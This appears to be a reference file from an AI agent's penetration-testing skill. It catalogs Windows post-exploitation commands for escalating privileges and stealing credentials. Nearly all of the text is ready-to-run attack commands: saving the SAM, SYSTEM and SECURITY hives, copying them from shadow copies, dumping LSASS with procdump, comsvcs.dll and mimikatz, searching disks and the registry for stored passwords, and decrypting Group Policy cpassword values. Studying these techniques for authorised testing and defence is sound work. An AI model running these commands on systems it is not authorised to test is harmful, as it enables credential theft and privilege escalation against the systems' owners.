# escalating-windows-privileges (continued - part 2)

# Kernel Exploits and Credential Access Reference

This reference is the exhaustive command catalog for the post-exploitation
phase of Windows privilege escalation: identifying and running kernel
exploits, dumping local credential stores, and harvesting passwords from
disk, memory, the registry, and Group Policy Preferences. The core
methodology (enumeration, service/DLL/registry/token abuse, UAC bypass,
scheduled tasks) stays inline in `SKILL.md`; this document holds the
low-level command reference those techniques hand off to once you need
credentials or a kernel-level escalation.

## Contents

- [Kernel Exploits](#kernel-exploits)
  - [Identify Windows Version](#identify-windows-version)
  - [Check Installed Patches](#check-installed-patches)
  - [Common Windows Exploits](#common-windows-exploits)
  - [Windows Exploit Suggester](#windows-exploit-suggester)
- [Credential Access](#credential-access)
  - [SAM/SYSTEM Dumping](#samsystem-dumping)
  - [LSASS Dumping](#lsass-dumping)
  - [Search for Passwords](#search-for-passwords)
- [Group Policy Preferences (GPP)](#group-policy-preferences-gpp)
  - [Search for GPP Files](#search-for-gpp-files)

## Kernel Exploits

### Identify Windows Version

```cmd
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
wmic os get Caption,CSDVersion,OSArchitecture,Version
```

### Check Installed Patches

```cmd
wmic qfe list
wmic qfe get Caption,Description,HotFixID,InstalledOn
```

### Common Windows Exploits

```cmd
# MS16-032 - Secondary Logon Handle (Windows 7-10, Server 2008-2012)
# MS17-010 - EternalBlue (Windows 7-10, Server 2008-2016)
# CVE-2021-1675 - PrintNightmare (Windows 7-11, Server 2008-2022)
# CVE-2021-36934 - HiveNightmare/SeriousSAM (Windows 10)

# Search exploits
searchsploit windows kernel | grep -i "privilege escalation"
```

### Windows Exploit Suggester

```bash
# On Linux
python windows-exploit-suggester.py --database 2021-09-01-mssb.xls --systeminfo systeminfo.txt
```

## Credential Access

### SAM/SYSTEM Dumping

```cmd
# Save registry hives (requires admin)
reg save HKLM\SAM C:\Temp\sam.hive
reg save HKLM\SYSTEM C:\Temp\system.hive
reg save HKLM\SECURITY C:\Temp\security.hive

# Extract hashes (on Linux)
samdump2 system.hive sam.hive
secretsdump.py -sam sam.hive -system system.hive LOCAL

# Volume Shadow Copy (requires admin)
vssadmin list shadows
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\Temp\sam
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\Temp\system
```

### LSASS Dumping

```cmd
# Task Manager method (GUI)
# Find lsass.exe -> Create Dump File

# procdump (Sysinternals)
procdump.exe -accepteula -ma lsass.exe lsass.dmp

# comsvcs.dll method
tasklist | findstr lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\Temp\lsass.dmp full

# Parse dump with mimikatz (offline)
sekurlsa::minidump lsass.dmp
sekurlsa::logonpasswords
```

### Search for Passwords

```cmd
# Files containing password strings
findstr /si password *.txt *.xml *.ini *.config
findstr /si password C:\*.txt C:\*.xml C:\*.ini

# Unattend files
dir /s *unattend.xml
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattended.xml

# PowerShell history
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# IIS web.config
type C:\inetpub\wwwroot\web.config
type C:\Windows\System32\inetsrv\config\applicationHost.config

# Saved credentials in registry
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
```

## Group Policy Preferences (GPP)

### Search for GPP Files

```cmd
# Find GPP XML files containing passwords
findstr /S /I cpassword \\<DOMAIN>\sysvol\<DOMAIN>\policies\*.xml

# Decrypt cpassword
gpp-decrypt <cpassword_value>
```

```powershell
# PowerShell
Get-GPPPassword
Get-CachedGPPPassword
```
